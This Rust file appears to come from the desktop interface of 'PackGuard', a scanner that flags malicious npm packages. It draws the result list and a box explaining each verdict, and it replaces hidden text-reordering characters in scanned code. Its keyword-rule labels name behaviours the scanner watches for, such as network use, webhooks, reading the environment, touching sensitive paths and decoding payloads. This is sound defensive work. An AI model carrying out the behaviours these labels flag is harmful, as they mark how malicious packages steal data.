use std::rc::Rc;

use gpui::{
    AnyElement, App, Bounds, ClickEvent, Context, Div, Entity, FontWeight, IntoElement,
    MouseButton, MouseDownEvent, MouseMoveEvent, MouseUpEvent, Pixels, ScrollEvent, SharedString,
    Window, canvas, div, fill, point, prelude::*, px, rgba, uniform_list,
};
use packguard_core::report::{
    BehaviourAnswer, CommandAnswer, CountAnswer, CountShape, InstallTrace, PackageResult, RuleHit,
    RulesAnswer, Started, StartedAnswer, Step, TellingWord, Verdict, View, WordAnswer,
};
use packguard_glass::PanelStyle;

use crate::{
    MONO,
    app::{BAR_HEIGHT, EDGE, FILTER, FILTERS, PANEL_WIDTH, PackGuard, Phase},
    code_ground,
    controls::{Tone, button, glass, note, quiet_button, reachable, segments, some, title},
    flow::Fate,
    grow::grow,
    ink,
    lively::{Scroller, growing, magnifier, shimmer},
    show::text_color,
    soft,
};

const ROW: f32 = 40.0;
const CODE_ROW: f32 = 18.0;
const CODE_COLUMNS: usize = 72;
const BOX_WIDTH: f32 = 720.0;
const SHAPE_LETTERS: usize = 130;
const COMMAND_LETTERS: usize = 120;
const STARTED_SHOWN: usize = 4;
const STEPS_SHOWN: usize = 4;
const RULES_SHOWN: usize = 4;
const SHAPES_TITLE: &str = "What weighed most in the count model's score";
const SHAPES_NOTE: &str = "Shapes of code and their weight. None of them is a reason on its own.";

/// Returns a verdict in a few words, with which stage it comes from where only one spoke.
pub fn verdict_text(verdict: &Verdict) -> &'static str {
    match verdict {
        Verdict::Harmless => "Harmless",
        Verdict::NotFlagged(_) => "Not flagged by Stage 1",
        Verdict::Malicious => "Malicious",
        Verdict::FlaggedByStage1 => "Flagged by Stage 1 only",
        Verdict::FlaggedByStage2 => "Flagged by Stage 2 only",
        Verdict::FlaggedStage2DidNotRun(_) => "Flagged by Stage 1",
        Verdict::Failed(_) => "Not judged",
    }
}

/// Returns a reason as the end of a text: with a space before it and one full stop behind it, or nothing.
fn because(reason: &str) -> String {
    let reason = reason.trim().trim_end_matches('.');
    if reason.is_empty() {
        String::new()
    } else {
        format!(" {reason}.")
    }
}

/// Returns what a verdict means and rests on, in a few sentences.
fn verdict_reason(result: &PackageResult) -> String {
    let part = if result.stage2.is_some_and(|answer| answer.is_part) {
        " Stage 2 read only a part of its code, because there is so much of it."
    } else {
        ""
    };
    let text: String = match &result.verdict {
        Verdict::Harmless => {
            "Neither stage flagged this package. No scanner finds everything, so this is no guarantee.".into()
        }
        Verdict::NotFlagged(reason) => format!(
            "Stage 1 did not flag this package. Stage 2 did not check it, so it is not called harmless.{}",
            because(reason.as_deref().unwrap_or_default())
        ),
        Verdict::FlaggedByStage1 => {
            "Only Stage 1 flagged this package. Stage 2 read its code and did not find it malicious. This can be \
             a false alarm, or malware that Stage 2 does not know. Look at the reasons below before you use it."
                .into()
        }
        Verdict::FlaggedByStage2 => {
            "Only Stage 2 flagged this package. It read the code and finds it malicious, while Stage 1 knows \
             nothing like it. Look at the package before you use it."
                .into()
        }
        Verdict::Malicious => {
            "Both stages flagged this package. Do not install or run it.".into()
        }
        Verdict::FlaggedStage2DidNotRun(reason) => format!(
            "Stage 1 flagged this package. Stage 2 did not check it, so treat it as suspicious.{}",
            because(reason)
        ),
        Verdict::Failed(message) => format!(
            "This package could not be judged, so nothing is known about it.{}",
            because(message)
        ),
    };
    text + part
}

/// Returns a number with three decimals, or a dash.
fn three(value: Option<f64>) -> String {
    value.map_or_else(|| "–".into(), |value| format!("{value:.3}"))
}

/// Returns the line that names the two model files a scan in light mode judged with, by their checksums.
fn model_fact(result: &PackageResult) -> Option<(&'static str, String)> {
    let checksum = packguard_core::packages::clean(result.model.as_ref()?);
    let text = format!("Light mode, models {checksum}, no references");
    Some(("Judged by", text))
}

/// Returns what the JavaScript count model found, in one line; a higher score is worse. The file's name comes from the
/// scanned package, so signs that hide or reorder text are replaced and only the end of a long name is shown.
fn count_text(answer: &CountAnswer) -> String {
    let (score, limit) = (answer.score, answer.threshold);
    if answer.flagged {
        let file = file_text(&answer.file);
        format!("flagged: built like malware, {score:.3} (limit {limit:.3}), in {file}")
    } else {
        format!("did not flag, {score:.3} (limit {limit:.3})")
    }
}

/// Returns the name of a file of the scanned package with signs that hide or reorder text replaced, and only the end of
/// a long one.
fn file_text(name: &str) -> String {
    let file = packguard_core::packages::clean(name);
    let letters = file.chars().count();
    if letters <= 48 {
        return file;
    }
    std::iter::once('…')
        .chain(file.chars().skip(letters - 47))
        .collect()
}

/// Returns what the count model of install commands found, in one line, with the commands it flagged.
fn command_text(answer: &CommandAnswer) -> String {
    let limit = answer.threshold;
    let Some(score) = answer.score else {
        return "no commands of its own to judge".into();
    };
    if !answer.flagged {
        return format!("did not flag, {score:.3} (limit {limit:.3})");
    }
    let words = answer.text.split_whitespace().collect::<Vec<_>>().join(" ");
    let mut text: String = packguard_core::packages::clean(&words);
    if text.chars().count() > COMMAND_LETTERS {
        text = text.chars().take(COMMAND_LETTERS - 1).collect();
        text.push('…');
    }
    format!("flagged: built like malware, {score:.3} (limit {limit:.3}): {text}")
}

/// Returns the first of the things that install scripts start and that `is_wanted` picks, with what `text` says of each.
fn started_text(
    trace: &InstallTrace,
    is_wanted: impl Fn(&Started) -> bool,
    text: impl Fn(&Started) -> String,
) -> Option<String> {
    let found: Vec<&Started> = trace.items.iter().filter(|item| is_wanted(item)).collect();
    let shown: Vec<String> = found
        .iter()
        .take(STARTED_SHOWN)
        .map(|item| text(item))
        .collect();
    let is_cut = found.len() > shown.len() || trace.total > trace.items.len() as u64;
    let more = if is_cut { ", and more" } else { "" };
    (!shown.is_empty()).then(|| format!("{}{more}", shown.join(", ")))
}

/// Returns the lines on what install scripts start: what was followed, what the keyword rule says about started
/// JavaScript, and what could not be read, which is never a reason to flag.
fn trace_facts(trace: &InstallTrace) -> Vec<(&'static str, String)> {
    let name = |item: &Started| match item.kind.as_str() {
        "script" => format!("npm run {}", file_text(&item.name)),
        _ => file_text(&item.name),
    };
    let mut facts = Vec::new();
    if let Some(text) = started_text(trace, |item| item.kind != "unread", name) {
        facts.push(("Install scripts start", text));
    }
    let flagged = started_text(
        trace,
        |item| item.flagged,
        |item| {
            let hits: Vec<&str> = item.hits.split_whitespace().map(hit_text).collect();
            format!("{}: {}", file_text(&item.name), hits.join(", "))
        },
    );
    if let Some(text) = flagged {
        let note = if trace.votes { "" } else { " (does not count)" };
        facts.push(("Keywords in started files", format!("{text}{note}")));
    }
    let unread = started_text(
        trace,
        |item| item.kind == "unread",
        |item| {
            if item.name.is_empty() {
                return item.reason.clone();
            }
            format!("{} ({})", file_text(&item.name), item.reason)
        },
    );
    if let Some(text) = unread {
        facts.push(("Started but not read", text));
    }
    facts
}

/// Returns what light mode says about the code that install scripts start, in one line; `None` when they start none.
fn started_code_text(answer: &StartedAnswer) -> Option<String> {
    let (score, limit) = (answer.score?, answer.threshold);
    Some(if answer.flagged {
        let file = file_text(&answer.file);
        format!("flagged: built like malware, {score:.3} (limit {limit:.3}), in {file}")
    } else {
        format!("did not flag, {score:.3} (limit {limit:.3})")
    })
}

/// Returns the lines on install scripts: what the count models say about their commands and about the code they start,
/// and what they start.
fn script_facts(result: &PackageResult) -> Vec<(&'static str, String)> {
    let model = result.script_model.as_ref();
    let mut facts: Vec<_> = model
        .map(|answer| ("Install-command count model", command_text(answer)))
        .into_iter()
        .collect();
    let started = result.started_code.as_ref().and_then(started_code_text);
    facts.extend(started.map(|text| ("Code started at install", text)));
    facts.extend(result.install_trace.iter().flat_map(trace_facts));
    facts
}

/// Returns a telling word with its points, and says so when it is the name of a module.
fn telling_text(word: &TellingWord) -> String {
    let text = packguard_core::packages::clean(&word.word);
    let kind = if word.kind == "module" {
        " (module)"
    } else {
        ""
    };
    format!("{text}{kind} {:.2}", word.points)
}

/// Returns the lines on the points for telling words: their sum and limit, and the words with the most points. A
/// package without JavaScript has no lines, as with the count model.
fn word_facts(answer: &WordAnswer) -> Vec<(&'static str, String)> {
    let Some(score) = answer.score else {
        return Vec::new();
    };
    let limit = answer.threshold;
    let said = if answer.flagged {
        "flagged: enough telling words"
    } else {
        "did not flag"
    };
    let sum = format!("{said}, {score:.2} points (limit {limit:.2})");
    let mut facts = vec![("Points for telling words", sum)];
    if !answer.words.is_empty() {
        let shown: Vec<String> = answer.words.iter().map(telling_text).collect();
        let hidden = answer.total.saturating_sub(shown.len() as u64);
        let more = if hidden > 0 {
            format!(", and {hidden} more")
        } else {
            String::new()
        };
        let text = format!("{}{more}", shown.join(", "));
        facts.push(("Words and their points", text));
    }
    facts
}

/// Returns what a package does or has in words, such as "reads a file, and the result is sent to the web" or "has no
/// readme". Names that this version of the app does not know are shown as they are.
fn step_text(step: &Step) -> String {
    use packguard_core::actions::{fact_text, text};
    let said = |name: &str| {
        let known = text(name).or_else(|| fact_text(name)).map(String::from);
        known.unwrap_or_else(|| packguard_core::packages::clean(name))
    };
    let result = |into: &String| format!(", and the result {}", into_text(into, said(into)));
    let more = step.into.as_ref().map(result).unwrap_or_default();
    format!("{}{more}", said(&step.action))
}

/// Returns where the result of an action goes: into what the action called `name` does, which is `said` in words.
fn into_text(name: &str, said: String) -> String {
    match name {
        "web.send" => "is sent to the web".into(),
        "web.get" => "is part of a web address it fetches".into(),
        "code.run" => "is run as code".into(),
        "program.start" => "is started as a program".into(),
        "file.write" => "is written to a file".into(),
        "file.read" => "says which file it reads".into(),
        _ => format!("is used where it {said}"),
    }
}

/// Returns the lines on what the whole package does, compared with known malware and known harmless packages. A package
/// that does nothing known has none, unless a file was too large to be looked at as a whole.
fn behaviour_facts(answer: &BehaviourAnswer) -> Vec<(&'static str, String)> {
    let mut facts = Vec::new();
    if let Some(score) = answer.score {
        let limit = answer.threshold;
        let said = if answer.flagged {
            "flagged: does what known malware does"
        } else {
            "did not flag"
        };
        let text = format!("{said}, {score:.3} (limit {limit:.3})");
        facts.push(("What the package does", text));
    }
    if !answer.steps.is_empty() {
        let shown: Vec<String> = answer
            .steps
            .iter()
            .take(STEPS_SHOWN)
            .map(step_text)
            .collect();
        facts.push(("Most like malware", shown.join("; ")));
    }
    if answer.in_parts > 0 {
        let files = match answer.in_parts {
            1 => "1 file".into(),
            n => format!("{n} files"),
        };
        let text = format!(
            "{files} of more than 8 MiB. Data that goes from one part of such a file to another is not seen"
        );
        facts.push(("Read in parts", text));
    }
    facts
}

/// Returns a written rule that is true for a package: its name, what it says about itself, and where its first text is.
fn rule_hit_text(rule: &RuleHit) -> String {
    let clean = packguard_core::packages::clean;
    let about = if rule.about.is_empty() {
        String::new()
    } else {
        format!(": {}", clean(&rule.about))
    };
    let file = rule.file.as_ref();
    let place = file.map(|file| format!(" (in {})", file_text(file)));
    format!("{}{about}{}", clean(&rule.name), place.unwrap_or_default())
}

/// Returns the lines on the written rules: whether they flag the package and why, the true ones with what each says about
/// itself, strong ones first, and why part of the package was not searched for them.
fn rules_facts(answer: &RulesAnswer) -> Vec<(&'static str, String)> {
    let (points, limit) = (answer.points, answer.limit);
    let said = if answer.matched.iter().any(|rule| rule.strong) {
        "flagged: a rule that is enough on its own is true".into()
    } else if answer.flagged && answer.unfinished && points < limit {
        "flagged: not all of it could be searched, and filler can hide code that way".into()
    } else if answer.flagged {
        format!("flagged: the rules that are true have {points} points together (limit {limit})")
    } else if answer.matched.is_empty() {
        "did not flag: none is true".into()
    } else {
        format!("did not flag, {points} points (limit {limit})")
    };
    let mut facts = vec![("Written rules", said)];
    if !answer.matched.is_empty() {
        let shown: Vec<String> = answer
            .matched
            .iter()
            .take(RULES_SHOWN)
            .map(rule_hit_text)
            .collect();
        let hidden = answer.total.saturating_sub(shown.len() as u64);
        let more = if hidden > 0 {
            format!("; and {hidden} more")
        } else {
            String::new()
        };
        facts.push(("Rules that are true", format!("{}{more}", shown.join("; "))));
    }
    if answer.unfinished {
        let why = if answer.because.is_empty() {
            "a limit was reached".into()
        } else {
            packguard_core::packages::clean(&answer.because)
        };
        let text = format!(
            "Part of the package was not searched, because {why}. True ones may be missing"
        );
        facts.push(("Rules not finished", text));
    }
    facts
}

/// Returns the height that lines of facts take in the box, about.
fn facts_height(rows: &[(&'static str, String)]) -> f32 {
    let lines = |text: &str| text.chars().count() / 56 + 1;
    rows.iter()
        .map(|(_, text)| lines(text) as f32 * 21.0 + 4.0)
        .sum()
}

/// Returns a code shape as it is shown. It is made from the scanned package, so it is treated like its file's name,
/// and a long one is cut to what fits two lines.
fn shape_text(shape: &str) -> String {
    let text = packguard_core::packages::clean(shape);
    if text.chars().count() <= SHAPE_LETTERS {
        return text;
    }
    text.chars()
        .take(SHAPE_LETTERS - 1)
        .chain(std::iter::once('…'))
        .collect()
}

/// Returns how much a code shape weighed and how often it occurs, rounded for people.
fn weight_text(shape: &CountShape) -> String {
    let times = match shape.times {
        1 => "once".into(),
        times => format!("{times} times"),
    };
    format!("{:.1} bits, {times}", shape.bits)
}

/// Returns the height the list of code shapes takes in the box, about.
fn shapes_height(shapes: &[CountShape]) -> f32 {
    if shapes.is_empty() {
        return 0.0;
    }
    let lines = |shape: &CountShape| shape_text(&shape.shape).chars().count() / 64 + 1;
    let rows = shapes.iter().map(|shape| lines(shape) as f32 * 18.0 + 4.0);
    52.0 + rows.sum::<f32>()
}

/// Lists the code shapes that weighed most in the count model's score. They explain the score and decide nothing.
fn shape_list(shapes: &[CountShape]) -> Div {
    let rows = shapes.iter().map(|shape| {
        div()
            .flex()
            .items_start()
            .gap(px(12.0))
            .child(
                div()
                    .flex_1()
                    .min_w_0()
                    .font_family(MONO)
                    .text_size(px(12.5))
                    .line_height(px(CODE_ROW))
                    .line_clamp(2)
                    .child(shape_text(&shape.shape)),
            )
            .child(
                div()
                    .flex_none()
                    .w(px(150.0))
                    .text_size(px(12.5))
                    .line_height(px(CODE_ROW))
                    .text_color(soft())
                    .child(weight_text(shape)),
            )
    });
    div()
        .flex()
        .flex_col()
        .gap(px(4.0))
        .child(div().child(SHAPES_TITLE))
        .child(note(SHAPES_NOTE).text_size(px(12.5)))
        .children(rows)
}

/// Returns what the install-script rule says. Next to the count model of install commands it only explains.
fn rule_text(result: &PackageResult) -> &'static str {
    match &result.script_model {
        Some(answer) if answer.keywords => "would flag, but the count model decides",
        _ if result.install_rule => "fired",
        _ => "did not fire",
    }
}

/// Returns what a word of the install-script rule stands for.
fn hit_text(word: &str) -> &str {
    match word {
        "net" => "uses the network",
        "webhook" => "calls a webhook",
        "host" => "reads the host",
        "env" => "reads the environment",
        "exec" => "runs a command",
        "encoding" => "encodes or decodes",
        "sensitive" => "touches a sensitive path",
        "obfuscation" => "looks obfuscated",
        "eval" => "runs text as code",
        "decode" => "decodes a payload",
        other => other,
    }
}

/// Splits code into rows for the screen: long lines are broken and signs that would hide or reorder text are shown
/// as a dot, so that what is shown is what is there.
pub fn code_rows(text: &str) -> Vec<SharedString> {
    let mut rows = Vec::new();
    for line in text.lines() {
        let mut row = String::new();
        let mut count = 0;
        for letter in line.chars() {
            let wide = if letter == '\t' || letter >= '\u{1100}' {
                2
            } else {
                1
            };
            if count + wide > CODE_COLUMNS {
                rows.push(SharedString::from(std::mem::take(&mut row)));
                count = 0;
            }
            match letter {
                '\t' => row.push_str("  "),
                '\u{200b}'..='\u{200f}'
                | '\u{202a}'..='\u{202e}'
                | '\u{2060}'..='\u{2069}'
                | '\u{feff}'
                | '\u{ad}' => row.push('·'),
                letter if letter.is_control() => row.push('·'),
                letter => row.push(letter),
            }
            count += wide;
        }
        rows.push(row.into());
    }
    rows
}

/// Makes the frame of a page: a glass panel over the ground, to the right of the run panel.
pub fn page_frame() -> Div {
    div()
        .absolute()
        .left(px(PANEL_WIDTH + 2.0 * EDGE))
        .right(px(EDGE))
        .top(px(BAR_HEIGHT + 2.0 * EDGE - 2.0))
        .bottom(px(EDGE))
        .occlude()
        .child(glass(PanelStyle::new(24.0, 6.0)))
}

/// Makes a coloured point for a fate.
fn fate_point(fate: Fate) -> Div {
    div()
        .flex_none()
        .size(px(10.0))
        .rounded(px(5.0))
        .bg(text_color(fate))
}

/// Lets the box with the reasons follow the pointer, wherever it goes, until its button is let go.
fn follow_pointer(view: Entity<PackGuard>) -> impl IntoElement {
    let paint = move |_: Bounds<Pixels>, _: (), window: &mut Window, _: &mut App| {
        let let_go = view.clone();
        window.on_mouse_event(move |event: &MouseMoveEvent, _, _, cx| {
            view.update(cx, |this, cx| {
                if let Some(detail) = &mut this.detail {
                    if event.pressed_button == Some(MouseButton::Left) {
                        detail.drag.follow(event.position);
                    } else {
                        detail.drag.grabbed = None;
                    }
                    cx.notify();
                }
            });
        });
        window.on_mouse_event(move |_: &MouseUpEvent, _, _, cx| {
            let_go.update(cx, |this, cx| {
                if let Some(detail) = &mut this.detail {
                    detail.drag.grabbed = None;
                    cx.notify();
                }
            });
        });
    };
    canvas(|_, _, _| {}, paint).absolute().size_0()
}

impl PackGuard {
    /// Draws the list of results, worst first, with search and a filter.
    pub(crate) fn list_page(&self, cx: &mut Context<Self>) -> AnyElement {
        let view = cx.entity();
        let on_pick = Rc::new(move |index: usize, _: &mut Window, cx: &mut App| {
            view.update(cx, |this, cx| {
                this.filter = index;
                this.sort(cx);
                cx.notify();
            });
        });
        let head = div()
            .flex()
            .flex_wrap()
            .items_center()
            .gap(px(12.0))
            .child(self.search_box(cx))
            .child(segments(
                FILTER,
                &FILTERS,
                82.0,
                self.filter,
                self.knob(FILTER),
                Some(on_pick),
            ))
            .child(div().flex_1())
            .when(!self.rows.is_empty(), |head| {
                head.child(button(
                    "export",
                    "Export…",
                    Tone::Plain,
                    Some(Box::new(cx.listener(|this, _: &ClickEvent, _, cx| {
                        this.export(cx);
                    }))),
                ))
            });
        let body = if self.order.is_empty() {
            self.empty_list().into_any_element()
        } else {
            self.rows_list(cx)
        };
        page_frame()
            .child(
                div()
                    .relative()
                    .size_full()
                    .p(px(18.0))
                    .flex()
                    .flex_col()
                    .gap(px(12.0))
                    .child(head)
                    .child(self.columns())
                    .child(body),
            )
            .into_any_element()
    }

    /// Draws the search of the list: a round button with a magnifying glass that unrolls into the field, so that what is
    /// next to it makes room.
    fn search_box(&self, cx: &mut Context<Self>) -> AnyElement {
        const CLOSED: f32 = 38.0;
        const OPEN: f32 = 236.0;
        let share = self.unroll.value;
        let wide = (CLOSED + (OPEN - CLOSED) * share).max(CLOSED);
        let is_open = self.is_searching || share > 0.0;
        let icon = magnifier(if self.is_searching { ink() } else { soft() });
        let opened = div()
            .id("search by name")
            .relative()
            .flex_none()
            .w(px(wide))
            .h(px(CLOSED))
            .rounded(px(CLOSED / 2.0))
            .overflow_hidden()
            .child(glass(PanelStyle::well(CLOSED / 2.0)))
            .when(is_open, |shown| {
                let field = div()
                    .absolute()
                    .left(px(CLOSED - 14.0))
                    .w(px(OPEN - CLOSED + 10.0));
                shown.child(field.child(self.search.clone()))
            })
            .child(
                div()
                    .absolute()
                    .left_0()
                    .top_0()
                    .size(px(CLOSED - 4.0))
                    .child(icon),
            );
        if is_open {
            let edge = if self.is_searching {
                rgba(0xc0c5cdff)
            } else {
                rgba(0x00000000)
            };
            return opened.border_2().border_color(edge).into_any_element();
        }
        reachable(opened)
            .role(gpui::Role::Button)
            .aria_label("Search by name")
            .cursor_pointer()
            .on_click(cx.listener(|this, _: &ClickEvent, window, cx| this.open_search(window, cx)))
            .into_any_element()
    }

    /// Says why the list is empty.
    fn empty_list(&self) -> impl IntoElement {
        let text = if !self.rows.is_empty() {
            "No package fits the search and the filter."
        } else if self.is_running() {
            "Packages appear here as soon as they are found."
        } else if self.phase == Phase::Idle {
            "No scan yet. Choose a folder or an npm name on the left."
        } else {
            "The scan had no results."
        };
        div()
            .flex_1()
            .flex()
            .items_center()
            .justify_center()
            .child(note(text))
    }

    /// Draws the headings of the list's columns.
    fn columns(&self) -> impl IntoElement {
        let column = |name: &'static str, wide: f32| div().flex_none().w(px(wide)).child(name);
        div()
            .px(px(14.0))
            .flex()
            .gap(px(12.0))
            .text_size(px(12.5))
            .text_color(soft())
            .child(div().w(px(10.0)))
            .child(div().flex_1().child("Package"))
            .child(column("Verdict", 170.0))
            .child(column("Distance", 66.0))
            .child(column("Stage 2", 60.0))
    }

    /// Draws the rows that are in sight. When one that waits comes into sight while nothing moves, it starts to shimmer.
    fn rows_list(&self, cx: &mut Context<Self>) -> AnyElement {
        let view = cx.entity();
        let rows = move |range: std::ops::Range<usize>, window: &mut Window, cx: &mut App| {
            let this = view.read(cx);
            let shown = range.filter_map(|index| Some((index, *this.order.get(index)?)));
            let lines = shown
                .map(|(index, row)| this.list_row(index, row, view.clone()))
                .collect::<Vec<_>>();
            if this.shimmers.get() && !this.animating {
                window.request_animation_frame();
            }
            lines
        };
        div()
            .flex_1()
            .min_h_0()
            .relative()
            .child(glass(PanelStyle::well(14.0)))
            .overflow_hidden()
            .on_scroll(cx.listener(|this, event: &ScrollEvent, window, _| {
                let scroll = this.list_scroll.0.borrow().base_handle.clone();
                let (offset, most) = (scroll.offset(), scroll.max_offset());
                this.wheel(Scroller::Page, event, offset, most, window);
            }))
            .child(
                uniform_list("results", self.order.len(), rows)
                    .track_scroll(&self.list_scroll)
                    .size_full()
                    .relative()
                    .top(px(self.pull.of(Scroller::Page))),
            )
            .into_any_element()
    }

    /// Draws one row of the list. Where something is not known yet a grey bar shimmers in the place it will have.
    fn list_row(&self, index: usize, row: usize, view: gpui::Entity<Self>) -> AnyElement {
        let package = &self.rows[row];
        let result = package.result.as_deref();
        let verdict = match (result, package.fate) {
            (Some(result), _) => verdict_text(&result.verdict),
            (None, Fate::Suspect) => "Flagged, Stage 2 reads",
            (None, Fate::Passed) => "Stage 2 reads",
            _ => "Waiting",
        };
        let score = result.map_or(package.score, |result| result.score);
        let stage2 = result.and_then(|result| result.stage2.as_ref());
        let is_picked = self.picked == Some(row);
        let waits = result.is_none() && !self.calm;
        let is_queued = waits && package.fate == Fate::Queued;
        if waits {
            self.shimmers.set(true);
        }
        let shown = self.freshness(package);
        let cell = |wide: f32, bar: Option<f32>, text: String| {
            let cell = div().flex_none().w(px(wide));
            match bar {
                Some(bar) => cell.child(shimmer(bar, self.clock)),
                None => cell.truncate().opacity(shown).child(text),
            }
        };
        div()
            .id(index)
            .h(px(ROW))
            .w_full()
            .px(px(14.0))
            .flex()
            .items_center()
            .gap(px(12.0))
            .cursor_pointer()
            .when(is_picked, |line| line.bg(rgba(0xffffff1c)))
            .hover(|line| line.bg(rgba(0xffffff14)))
            .on_click(move |event: &ClickEvent, _, cx| {
                view.update(cx, |this, cx| this.open_detail(row, event.position(), cx));
            })
            .child(fate_point(package.fate))
            .child(
                div()
                    .flex_1()
                    .min_w_0()
                    .flex()
                    .gap(px(8.0))
                    .child(div().truncate().child(package.name.clone()))
                    .child(
                        div()
                            .flex_none()
                            .text_color(soft())
                            .child(package.version.clone()),
                    )
                    .children(package.claims.as_ref().map(|claims| {
                        div()
                            .truncate()
                            .text_color(text_color(Fate::Flagged))
                            .child(format!("calls itself {claims}"))
                    })),
            )
            .child(
                cell(170.0, is_queued.then_some(112.0), verdict.into())
                    .id("verdict")
                    .aria_label(verdict)
                    .text_color(text_color(package.fate)),
            )
            .child(cell(66.0, is_queued.then_some(40.0), three(score)))
            .child(cell(
                60.0,
                waits.then_some(42.0),
                stage2.map_or_else(|| "–".into(), |answer| percent(answer.prob)),
            ))
            .into_any_element()
    }

    /// Draws the box with the reasons for a verdict, growing out of where it was opened.
    pub(crate) fn detail_box(&self, window: &Window, cx: &mut Context<Self>) -> Option<AnyElement> {
        let detail = self.detail.as_ref()?;
        let package = self.rows.get(detail.row)?;
        let result = package.result.as_deref()?;
        let size = window.viewport_size();
        let (width, height) = (f32::from(size.width), f32::from(size.height));
        let left = PANEL_WIDTH + 2.0 * EDGE;
        let wide = BOX_WIDTH.min(width - left - EDGE);
        let top = BAR_HEIGHT + 2.0 * EDGE;
        let shapes = result
            .count_model
            .as_ref()
            .map_or(&[][..], |answer| &answer.shapes);
        let words = result.word_points.as_ref().map(word_facts);
        let behaviour = result.behaviour.as_ref().map(behaviour_facts);
        let rules = result.rules.as_ref().map(rules_facts);
        let added_height = facts_height(&script_facts(result))
            + facts_height(&words.unwrap_or_default())
            + facts_height(&rules.unwrap_or_default())
            + facts_height(&behaviour.unwrap_or_default());
        let scrolls = !shapes.is_empty() || added_height > 0.0;
        let tall = if result.chunks.is_empty() {
            356.0 + shapes_height(shapes) + added_height
        } else {
            height - top - 2.0 * EDGE
        }
        .min(height - top - EDGE);
        let origin = detail.popup.origin;
        let from = f32::from(origin.x) - wide / 2.0;
        let x = from.clamp(left, (width - wide - EDGE).max(left)) + detail.drag.moved[0];
        let x = x.clamp(left - wide + 200.0, width - 200.0);
        let y = (f32::from(origin.y) - tall / 2.0).clamp(top, (height - tall - EDGE).max(top));
        let y = (y + detail.drag.moved[1]).clamp(EDGE, height - 80.0);
        let grown = detail.popup.grown.value.max(0.0);
        let color = text_color(package.fate);
        let version = if package.version.is_empty() {
            "no version".into()
        } else {
            package.version.clone()
        };
        let content = div()
            .id("reasons")
            .occlude()
            .size_full()
            .p(px(22.0))
            .flex()
            .flex_col()
            .gap(px(12.0))
            .child(
                div()
                    .id("handle")
                    .flex()
                    .items_center()
                    .gap(px(10.0))
                    .cursor_grab()
                    .on_mouse_down(
                        MouseButton::Left,
                        cx.listener(|this, event: &MouseDownEvent, _, cx| {
                            if let Some(detail) = &mut this.detail {
                                detail.drag.grab(event.position);
                                cx.notify();
                            }
                        }),
                    )
                    .when(detail.drag.grabbed.is_some(), |handle| {
                        handle.child(follow_pointer(cx.entity()))
                    })
                    .child(div().relative().flex_none().size(px(10.0)).child(growing(
                        &detail.popup,
                        move |bounds, scale, window| {
                            let point = fill(bounds, color);
                            window.paint_quad(point.corner_radii(px(5.0 * scale)));
                        },
                    )))
                    .child(title(package.name.clone()).truncate())
                    .child(div().flex_none().text_color(soft()).child(version))
                    .child(div().flex_1())
                    .child(quiet_button(
                        "close reasons",
                        "Close",
                        cx.listener(|this, _: &ClickEvent, window, cx| {
                            this.close_detail(cx);
                            this.focus.focus(window, cx);
                        }),
                    )),
            )
            .child(
                div()
                    .text_size(px(17.0))
                    .font_weight(FontWeight::MEDIUM)
                    .text_color(color)
                    .child(verdict_text(&result.verdict)),
            )
            .child(div().child(verdict_reason(result)))
            .child(self.facts(result))
            .when(!shapes.is_empty(), |content| {
                content.child(shape_list(shapes))
            })
            .when(!result.chunks.is_empty(), |content| {
                let code = self.code(result, detail.chunk, cx);
                content.child(code.when(scrolls, |code| code.min_h(px(220.0))))
            })
            .when(scrolls, |content| content.overflow_y_scroll());
        let mut style = PanelStyle::new(26.0, 14.0).opacity((grown * 3.0).min(1.0));
        style.tint[3] = 0.56;
        style.turn = detail.drag.tilt.value;
        let boxed = grow(content, style, origin, grown);
        Some(
            div()
                .absolute()
                .left(px(x))
                .top(px(y))
                .w(px(wide))
                .h(px(tall))
                .child(boxed)
                .into_any_element(),
        )
    }

    /// Lists what the verdict rests on.
    fn facts(&self, result: &PackageResult) -> impl IntoElement {
        let mut facts: Vec<(&'static str, String)> = model_fact(result).into_iter().collect();
        if result.score.is_some() {
            let limit = three(result.threshold);
            let view = match result.score_view.as_deref() {
                Some("normalized") => ", in the normalised view",
                Some("raw") => ", in the code as it is",
                _ => "",
            };
            facts.push((
                "Distance to known malware",
                format!("{} (raw limit {limit}{view})", three(result.score)),
            ));
        } else if result.model.is_none() && !matches!(result.verdict, Verdict::Failed(_)) {
            let text = "No JavaScript and no install scripts";
            facts.push(("Distance to known malware", text.into()));
        }
        if let Some(closest) = &result.closest {
            facts.push((
                "Closest known malware",
                format!("{} at {}", closest.package, three(closest.ncd)),
            ));
        }
        if result.install_rule || !result.rule_hits.is_empty() {
            let hits: Vec<&str> = result.rule_hits.iter().map(|hit| hit_text(hit)).collect();
            let fired = rule_text(result);
            let hits = if hits.is_empty() {
                String::new()
            } else {
                format!(": {}", hits.join(", "))
            };
            facts.push(("Install-script rule", format!("{fired}{hits}")));
        }
        facts.extend(script_facts(result));
        if let Some(answer) = &result.count_model {
            facts.push(("JavaScript count model", count_text(answer)));
        }
        facts.extend(result.word_points.iter().flat_map(word_facts));
        facts.extend(result.behaviour.iter().flat_map(behaviour_facts));
        facts.extend(result.rules.iter().flat_map(rules_facts));
        if let Some(answer) = &result.stage2 {
            facts.push((
                "Stage 2: probability of malware",
                format!(
                    "{} (limit {})",
                    percent(answer.prob),
                    percent(answer.threshold)
                ),
            ));
        }
        if result.benign_vetoed > 0 {
            facts.push((
                "Closer to harmless code",
                format!(
                    "{} not counted",
                    some(result.benign_vetoed as usize, "chunk")
                ),
            ));
        }
        if let Some(claims) = &result.claims {
            facts.push((
                "Another name inside",
                format!("Its package.json says {claims}"),
            ));
        }
        if !result.path.as_os_str().is_empty() {
            facts.push(("Where it is", result.path.display().to_string()));
        }
        if result.low_confidence {
            let text = "Only very short code was there to compare";
            facts.push(("Low confidence", text.into()));
        }
        div()
            .flex()
            .flex_col()
            .gap(px(4.0))
            .children(facts.into_iter().map(|(name, value)| {
                div()
                    .flex()
                    .gap(px(12.0))
                    .child(
                        div()
                            .flex_none()
                            .w(px(214.0))
                            .text_color(soft())
                            .child(name),
                    )
                    .child(div().flex_1().min_w_0().child(value))
            }))
    }

    /// Shows one flagged piece of code on a solid panel, only as text, with buttons for the others.
    fn code(&self, result: &PackageResult, shown: usize, cx: &mut Context<Self>) -> Div {
        let count = result.chunks.len();
        let shown = shown.min(count - 1);
        let chunk = &result.chunks[shown];
        let same_file = || {
            let mut others = result
                .chunks
                .iter()
                .filter(|other| other.file == chunk.file);
            others.find(|other| !other.text.is_empty())
        };
        let source = if chunk.text.is_empty() {
            same_file().unwrap_or(chunk)
        } else {
            chunk
        };
